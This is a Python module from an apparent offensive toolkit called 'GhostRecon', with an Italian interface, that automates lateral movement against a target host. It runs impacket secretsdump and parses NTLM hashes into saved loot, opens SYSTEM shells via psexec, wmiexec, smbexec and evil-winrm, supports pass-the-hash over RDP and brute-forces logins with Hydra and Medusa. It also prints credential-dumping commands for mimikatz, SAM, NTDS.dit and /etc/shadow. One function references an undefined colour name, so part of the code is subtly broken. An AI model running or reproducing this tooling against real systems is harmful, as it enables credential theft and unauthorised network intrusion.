# -*- coding: utf-8 -*-
"""
pass_attacks.py — GhostRecon
Lateral movement: secretsdump, psexec, wmiexec, evil-winrm, xfreerdp, PTH.
"""

import re
from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, now_ts
from modules.output.alert_engine import analyze_and_alert


def menu_pass_attacks(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db
    domain    = session.domain or ""

    print_module_banner(
        "LATERAL MOVEMENT / PASS ATTACKS",
        f"GhostRecon · target: {target_ip}",
        color=R
    )

    opts = [
        ("secretsdump",         "Dump hash/secrets da remoto (impacket)",     ""),
        ("psexec.py",           "Shell SYSTEM via SMB (impacket)",            ""),
        ("wmiexec.py",          "Shell via WMI (semi-interattiva)",           ""),
        ("smbexec.py",          "Shell via SMB service (più stealth)",        ""),
        ("evil-winrm",          "Shell WinRM (HTTP 5985/HTTPS 5986)",         ""),
        ("xfreerdp",            "Connessione RDP grafica",                    ""),
        ("atexec.py",           "Esecuzione comando via Task Scheduler",      ""),
        ("CME exec",            "Esecuzione comando via CrackMapExec",        "new"),
        ("Hydra brute force",   "Brute force su SSH/RDP/SMB/FTP",            "new"),
        ("Medusa brute force",  "Brute force alternativo",                    "new"),
        ("Hash dump locale",    "Tips dump hash su host compromesso",         "new"),
    ]

    while True:
        print_menu("PASS ATTACKS / LATERAL MOVEMENT", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _secretsdump(target_ip, domain, session, out_dir, db)
        elif choice == 2:
            _psexec(target_ip, domain, session, out_dir, db)
        elif choice == 3:
            _wmiexec(target_ip, domain, session, out_dir, db)
        elif choice == 4:
            _smbexec(target_ip, domain, session, out_dir, db)
        elif choice == 5:
            _evil_winrm(target_ip, domain, session, out_dir, db)
        elif choice == 6:
            _xfreerdp(target_ip, domain, session)
        elif choice == 7:
            _atexec(target_ip, domain, session, out_dir, db)
        elif choice == 8:
            _cme_exec(target_ip, domain, session, out_dir, db)
        elif choice == 9:
            _hydra_brute(target_ip, out_dir, db, jobs)
        elif choice == 10:
            _medusa_brute(target_ip, out_dir, db, jobs)
        elif choice == 11:
            _hash_dump_tips(target_ip, domain)
        pause()


def _build_impacket_target(domain, user, pwd, hash_val, target_ip) -> str:
    """Costruisce stringa target impacket."""
    dom = f"{domain}/" if domain else ""
    if hash_val:
        return f"{dom}{user}@{target_ip} -hashes :{hash_val}"
    elif user and pwd:
        return f"{dom}{user}:{pwd}@{target_ip}"
    elif user:
        return f"{dom}{user}@{target_ip}"
    else:
        return f"@{target_ip}"


def _get_creds(session) -> tuple:
    """Ritorna (user, pwd, hash_val) da sessione o input."""
    if session.hashes:
        u, h, ht = session.hashes[0]
        if ask_yes_no(f"Usare hash in sessione ({u}:{h[:16]}...)?", default=True):
            return u, None, h
    if session.usernames and session.passwords:
        u, p = session.usernames[0], session.passwords[0]
        if ask_yes_no(f"Usare credenziali sessione ({u})?", default=True):
            return u, p, None
    u = ask_string("Username")
    p = ask_string("Password (INVIO se usi hash)", allow_empty=True)
    h = ask_string("NTLM hash (INVIO se usi password)", allow_empty=True) if not p else None
    return u, p or None, h or None


def _secretsdump(target_ip, domain, session, out_dir, db):
    section("impacket — secretsdump")
    tool = "secretsdump.py" if tool_ok("secretsdump.py") else "impacket-secretsdump"
    if not tool_ok(tool):
        warn("secretsdump non trovato. Installa: pip install impacket")
        return

    user, pwd, hash_val = _get_creds(session)
    target = _build_impacket_target(domain, user, pwd, hash_val, target_ip)
    out_file = out_dir / "secretsdump.txt"

    cmd = f"{tool} {target} 2>&1 | tee {out_file}"
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=120)

    # Estrai hash
    ntlm = re.findall(r"(\w+):(\d+):([a-fA-F0-9]{32}):([a-fA-F0-9]{32})", output)
    if ntlm:
        found(f"Hash NTLM trovati: {len(ntlm)}")
        hashes_content = []
        for user_h, uid, lm, nt in ntlm:
            line = f"{user_h}:{uid}:{lm}:{nt}:::"
            ok(f"  {M}{user_h}{RST}:{DIM}{nt}{RST}")
            hashes_content.append(line)
            if db:
                db.add_cred("ntlm", username=user_h, hash_val=f"{lm}:{nt}",
                             hash_type="NTLM", host_ip=target_ip, domain=domain)
            session.add_credential(user_h, hash_val=f"{lm}:{nt}", hash_type="NTLM",
                                   service="ntlm", domain=domain)
        from modules.output.utils import save_loot
        save_loot(out_dir, "ntlm_hashes.txt", "\n".join(hashes_content))
        tip(f"Crack: hashcat -m 1000 {out_dir}/loot/ntlm_hashes.txt /usr/share/wordlists/rockyou.txt")

    # Cerca krbtgt per golden ticket
    if "krbtgt" in output.lower():
        found("Hash krbtgt trovato — Golden Ticket possibile!")
        if db:
            db.add_loot("krbtgt_hash", "krbtgt_from_secretsdump",
                        content=output, host_ip=target_ip)


def _psexec(target_ip, domain, session, out_dir, db):
    section("impacket — psexec.py (SYSTEM shell)")
    tool = "psexec.py" if tool_ok("psexec.py") else "impacket-psexec"
    if not tool_ok(tool):
        warn("psexec.py non trovato.")
        return
    user, pwd, hash_val = _get_creds(session)
    target = _build_impacket_target(domain, user, pwd, hash_val, target_ip)
    cmd = f"{tool} {target} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    tip("Shell interattiva SYSTEM — digita 'exit' per uscire")
    import subprocess
    subprocess.run(cmd, shell=True)
    if db:
        db.log_action("lateral", "psexec", f"shell on {target_ip}", target_ip)


def _wmiexec(target_ip, domain, session, out_dir, db):
    section("impacket — wmiexec.py")
    tool = "wmiexec.py" if tool_ok("wmiexec.py") else "impacket-wmiexec"
    if not tool_ok(tool):
        warn("wmiexec.py non trovato.")
        return
    user, pwd, hash_val = _get_creds(session)
    target = _build_impacket_target(domain, user, pwd, hash_val, target_ip)

    mode_opts = [
        ("Shell interattiva", "Apri shell semi-interattiva"),
        ("Comando singolo",   "Esegui un comando e leggi l'output"),
    ]
    print_menu("Modalità WMI", mode_opts, back=False)
    m = ask_choice("Modo", 2, allow_zero=False)

    if m == 1:
        import subprocess
        subprocess.run(f"{tool} {target}", shell=True)
    else:
        cmd_to_run = ask_string("Comando da eseguire (es. whoami /all)")
        out, _, _ = run(f'{tool} {target} "{cmd_to_run}" 2>&1', timeout=60)
        print(out)
        save_output(out_dir, "wmiexec_output.txt", out)


def _smbexec(target_ip, domain, session, out_dir, db):
    section("impacket — smbexec.py (stealth)")
    tool = "smbexec.py" if tool_ok("smbexec.py") else "impacket-smbexec"
    if not tool_ok(tool):
        warn("smbexec.py non trovato.")
        return
    user, pwd, hash_val = _get_creds(session)
    target = _build_impacket_target(domain, user, pwd, hash_val, target_ip)
    import subprocess
    subprocess.run(f"{tool} {target}", shell=True)


def _evil_winrm(target_ip, domain, session, out_dir, db):
    section("evil-winrm — WinRM Shell")
    if not tool_ok("evil-winrm"):
        warn("evil-winrm non trovato.")
        tip("Installa: gem install evil-winrm")
        return
    user, pwd, hash_val = _get_creds(session)
    if hash_val:
        cmd = f"evil-winrm -i {target_ip} -u '{user}' -H '{hash_val}'"
    else:
        cmd = f"evil-winrm -i {target_ip} -u '{user}' -p '{pwd}'"
    info(f"Comando: {Y}{cmd}{RST}")
    tip("Comandi utili in evil-winrm: upload, download, menu, Bypass-4MSI")
    import subprocess
    subprocess.run(cmd, shell=True)
    if db:
        db.log_action("lateral", "evil-winrm", f"shell on {target_ip}", target_ip)


def _xfreerdp(target_ip, domain, session):
    section("xfreerdp — RDP Connection")
    if not tool_ok("xfreerdp"):
        warn("xfreerdp non trovato. Installa: apt install freerdp2-x11")
        return
    user, pwd, hash_val = _get_creds(session)
    dom_flag = f"/d:{domain}" if domain else ""

    if hash_val:
        tip("PTH via RDP richiede 'Restricted Admin Mode' abilitato sul target")
        cmd = f"xfreerdp /v:{target_ip} /u:{user} /pth:{hash_val} {dom_flag} /cert:ignore +clipboard /dynamic-resolution"
    else:
        cmd = f"xfreerdp /v:{target_ip} /u:{user} /p:'{pwd}' {dom_flag} /cert:ignore +clipboard /dynamic-resolution"

    info(f"Comando: {Y}{cmd}{RST}")
    import subprocess
    subprocess.Popen(cmd, shell=True)
    ok("xfreerdp avviato in background")


def _atexec(target_ip, domain, session, out_dir, db):
    section("impacket — atexec.py (Task Scheduler)")
    tool = "atexec.py" if tool_ok("atexec.py") else "impacket-atexec"
    if not tool_ok(tool):
        warn("atexec.py non trovato.")
        return
    user, pwd, hash_val = _get_creds(session)
    target = _build_impacket_target(domain, user, pwd, hash_val, target_ip)
    cmd_to_run = ask_string("Comando da eseguire", default="whoami /all")
    cmd = f'{tool} {target} "{cmd_to_run}" 2>&1'
    info(f"Comando: {Y}{cmd}{RST}")
    out, _ = run_live(cmd, timeout=60)
    save_output(out_dir, "atexec_output.txt", out)


def _cme_exec(target_ip, domain, session, out_dir, db):
    section("CrackMapExec — Command Execution")
    cme = "crackmapexec" if tool_ok("crackmapexec") else "cme"
    user, pwd, hash_val = _get_creds(session)

    exec_method_opts = [
        ("wmiexec",    "WMI — semi-interattivo"),
        ("smbexec",    "SMB service"),
        ("mmcexec",    "MMC via DCOM"),
        ("atexec",     "Task Scheduler"),
    ]
    print_menu("Metodo esecuzione", exec_method_opts, back=False)
    em = ask_choice("Metodo", 4, allow_zero=False)
    exec_method = exec_method_opts[em-1][0]

    cmd_to_run = ask_string("Comando (es. whoami)", default="whoami /all")
    cred_str = f"-u '{user}' -H '{hash_val}'" if hash_val else f"-u '{user}' -p '{pwd}'"
    dom_flag = f"--domain {domain}" if domain else ""

    cmd = f"{cme} smb {target_ip} {cred_str} {dom_flag} --exec-method {exec_method} -x '{cmd_to_run}' 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    out, _ = run_live(cmd, timeout=60)
    save_output(out_dir, f"cme_exec_{exec_method}.txt", out)


def _hydra_brute(target_ip, out_dir, db, jobs):
    section("Hydra — Brute Force")
    if not tool_ok("hydra"):
        warn("hydra non trovato. Installa: apt install hydra")
        return

    from modules.output.utils import get_wordlist
    service_opts = [
        ("ssh",   "SSH port 22"),
        ("rdp",   "RDP port 3389"),
        ("smb",   "SMB port 445"),
        ("ftp",   "FTP port 21"),
        ("http-post-form", "HTTP form login"),
        ("winrm", "WinRM port 5985"),
    ]
    print_menu("Servizio target", service_opts, back=False)
    sc = ask_choice("Servizio", len(service_opts), allow_zero=False)
    service = service_opts[sc-1][0]

    users = get_wordlist("users") or ask_string("Path wordlist utenti")
    pwds  = get_wordlist("passwords") or ask_string("Path wordlist password")

    port_map = {"ssh": "22", "rdp": "3389", "smb": "445", "ftp": "21",
                "http-post-form": "80", "winrm": "5985"}
    port = port_map.get(service, "")

    if service == "http-post-form":
        form_path = ask_string("Form path (es. /login)")
        post_data = ask_string("POST data (es. user=^USER^&pass=^PASS^:Invalid)")
        svc_flag = f"http-post-form '{form_path}:{post_data}'"
    else:
        svc_flag = service

    out_file = out_dir / f"hydra_{service}.txt"
    cmd = f"hydra -L {users} -P {pwds} -o {out_file} -t 4 {target_ip} {svc_flag} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    warn("Hydra genererà molti tentativi di login — attenzione al lockout!")

    if jobs and ask_yes_no("Eseguire in background?", default=True):
        jobs.submit(f"hydra_{service}", cmd, out_file, timeout=1800)
        return

    output, _ = run_live(cmd, timeout=1800)
    valid = re.findall(r"\[.*?\]\s+host:\s*\S+\s+login:\s*(\S+)\s+password:\s*(\S+)", output)
    if valid:
        found(f"Credenziali trovate: {valid}")
        for u, p in valid:
            if db:
                db.add_cred(service, username=u, password=p, host_ip=target_ip)


def _medusa_brute(target_ip, out_dir, db, jobs):
    section("Medusa — Brute Force")
    if not tool_ok("medusa"):
        warn("medusa non trovato. Installa: apt install medusa")
        return

    from modules.output.utils import get_wordlist
    service_opts = [("ssh", "SSH"), ("smb", "SMB"), ("ftp", "FTP"),
                    ("rdp", "RDP"), ("http", "HTTP"), ("mssql", "MSSQL")]
    print_menu("Servizio", service_opts, back=False)
    sc = ask_choice("Servizio", len(service_opts), allow_zero=False)
    service = service_opts[sc-1][0]

    users = get_wordlist("users") or ask_string("Path wordlist utenti")
    pwds  = get_wordlist("passwords") or ask_string("Path wordlist password")
    out_file = out_dir / f"medusa_{service}.txt"
    cmd = f"medusa -h {target_ip} -U {users} -P {pwds} -M {service} -t 4 -O {out_file} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")

    if jobs and ask_yes_no("Eseguire in background?", default=True):
        jobs.submit(f"medusa_{service}", cmd, out_file, timeout=1800)
        return
    run_live(cmd, timeout=1800)


def _hash_dump_tips(target_ip, domain):
    section("Hash Dump — Tips su host compromesso")
    tips_list = [
        ("mimikatz (Windows)",
         "sekurlsa::logonpasswords\nlsadump::sam\nlsadump::dcsync /domain:{} /user:krbtgt".format(domain)),
        ("secretsdump (remoto)",
         f"secretsdump.py {domain}/user:pass@{target_ip}"),
        ("reg save (backup SAM)",
         "reg save HKLM\\SYSTEM system.save\nreg save HKLM\\SAM sam.save\nreg save HKLM\\SECURITY security.save"),
        ("Volume Shadow Copy",
         "vssadmin create shadow /for=C:\\\ncopy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\NTDS.dit ."),
        ("ntdsutil (NTDS.dit)",
         'ntdsutil "ac in ntds" "ifm" "cr fu C:\\temp\\ntds" q q'),
        ("Linux /etc/shadow",
         "cat /etc/shadow\nunshadow /etc/passwd /etc/shadow > crackme.txt\njohn crackme.txt"),
    ]
    print(f"\n  {B}Tecniche dump hash:{RST}\n")
    for name, cmd in tips_list:
        print(f"  {Y}▶{RST} {W}{name}{RST}")
        for line in cmd.split("\n"):
            print(f"    {DIM}{line}{RST}")
        print()
